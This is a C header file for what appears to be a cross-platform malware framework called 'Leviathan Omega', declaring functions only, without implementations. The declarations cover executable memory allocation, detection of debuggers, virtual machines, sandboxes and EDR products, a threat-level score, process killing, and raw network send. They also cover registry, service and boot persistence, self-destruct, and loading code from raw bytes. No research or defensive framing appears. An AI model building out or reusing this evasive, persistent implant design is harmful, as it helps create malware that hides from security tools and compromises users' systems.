/*
 * LEVIATHAN OMEGA — PLATFORM ABSTRACTION LAYER (PAL) HEADER
 *
 * Unified API for Linux, macOS, Windows, Android, iOS.
 * All core/ modules call pal_*() instead of OS-specific APIs.
 *
 * The PAL detects the OS at compile time and links the correct
 * implementation file (pal_linux.c, pal_windows.c, etc.)
 */

#ifndef PAL_H
#define PAL_H

#include "leviathan.h"

/* ═══════ OS Detection ═══════ */

#if defined(_WIN32) || defined(_WIN64)
    #define PAL_OS_WINDOWS 1
    #define PAL_OS_NAME "Windows"
#elif defined(__APPLE__)
    #include <TargetConditionals.h>
    #if TARGET_OS_IPHONE || TARGET_OS_SIMULATOR
        #define PAL_OS_IOS 1
        #define PAL_OS_NAME "iOS"
    #else
        #define PAL_OS_MACOS 1
        #define PAL_OS_NAME "macOS"
    #endif
#elif defined(__ANDROID__)
    #define PAL_OS_ANDROID 1
    #define PAL_OS_NAME "Android"
#elif defined(__linux__)
    #define PAL_OS_LINUX 1
    #define PAL_OS_NAME "Linux"
#else
    #define PAL_OS_UNKNOWN 1
    #define PAL_OS_NAME "Unknown"
#endif

/* ═══════ Types ═══════ */

typedef enum {
    PAL_OS_LINUX_E = 0,
    PAL_OS_MACOS_E,
    PAL_OS_WINDOWS_E,
    PAL_OS_ANDROID_E,
    PAL_OS_IOS_E,
    PAL_OS_UNKNOWN_E
} PALOSType;

typedef enum {
    PAL_PROT_NONE = 0,
    PAL_PROT_READ = 1,
    PAL_PROT_WRITE = 2,
    PAL_PROT_EXEC = 4,
    PAL_PROT_RWX = 7
} PALProt;

/* Thread function signature */
typedef void (*pal_thread_fn)(void *);

/* ═══════ Memory API ═══════ */
void*   pal_alloc(u32 size);
void    pal_free(void *ptr);
void*   pal_alloc_exec(u32 size);
int     pal_protect(void *addr, u32 size, PALProt prot);
void    pal_zero(void *ptr, u32 size);

/* ═══════ Thread API ═══════ */
int     pal_thread_create(pal_thread_fn fn);
void    pal_sleep(u32 ms);
u64     pal_get_tick_ms(void);

/* ═══════ Process API ═══════ */
u32     pal_get_pid(void);
int     pal_process_kill(u32 pid);
int     pal_is_debugged(void);
int     pal_is_vm(void);
int     pal_is_sandbox(void);
int     pal_is_hypervisor(void);
int     pal_is_edr_present(void);
float   pal_compute_threat_level(void);

/* ═══════ Filesystem API ═══════ */
int     pal_file_write(const char *path, const u8 *data, u32 len);
int     pal_file_read(const char *path, u8 *buf, u32 max);
int     pal_file_delete(const char *path);
int     pal_file_exists(const char *path);
int     pal_file_append(const char *path, const u8 *data, u32 len);

/* ═══════ Network API ═══════ */
int     pal_tcp_connect(const char *host, u16 port);
int     pal_send(int sock, const u8 *data, u32 len);
int     pal_recv(int sock, u8 *buf, u32 max);
void    pal_close(int sock);
int     pal_udp_send(const char *host, u16 port, const u8 *data, u32 len);

/* ═══════ Entropy API ═══════ */
u64     pal_rdtsc(void);
int     pal_rdrand(u64 *out);
void    pal_entropy(u8 *out, u32 len);

/* ═══════ Persistence API ═══════ */
int     pal_persist_reg(void);
int     pal_persist_service(void);
int     pal_persist_boot(void);
int     pal_persist_all(void);

/* ═══════ Self-destruct API ═══════ */
void    pal_self_destruct(void);

/* ═══════ OS Identification ═══════ */
PALOSType pal_get_os(void);
const char* pal_get_os_name(void);

/* ═══════ Module loading ═══════ */
typedef void (*pal_module_entry)(void);
pal_module_entry pal_module_load(const u8 *code, u32 size);

/* ═══════ Network init ═══════ */
void    pal_net_init(void);

#endif /* PAL_H */
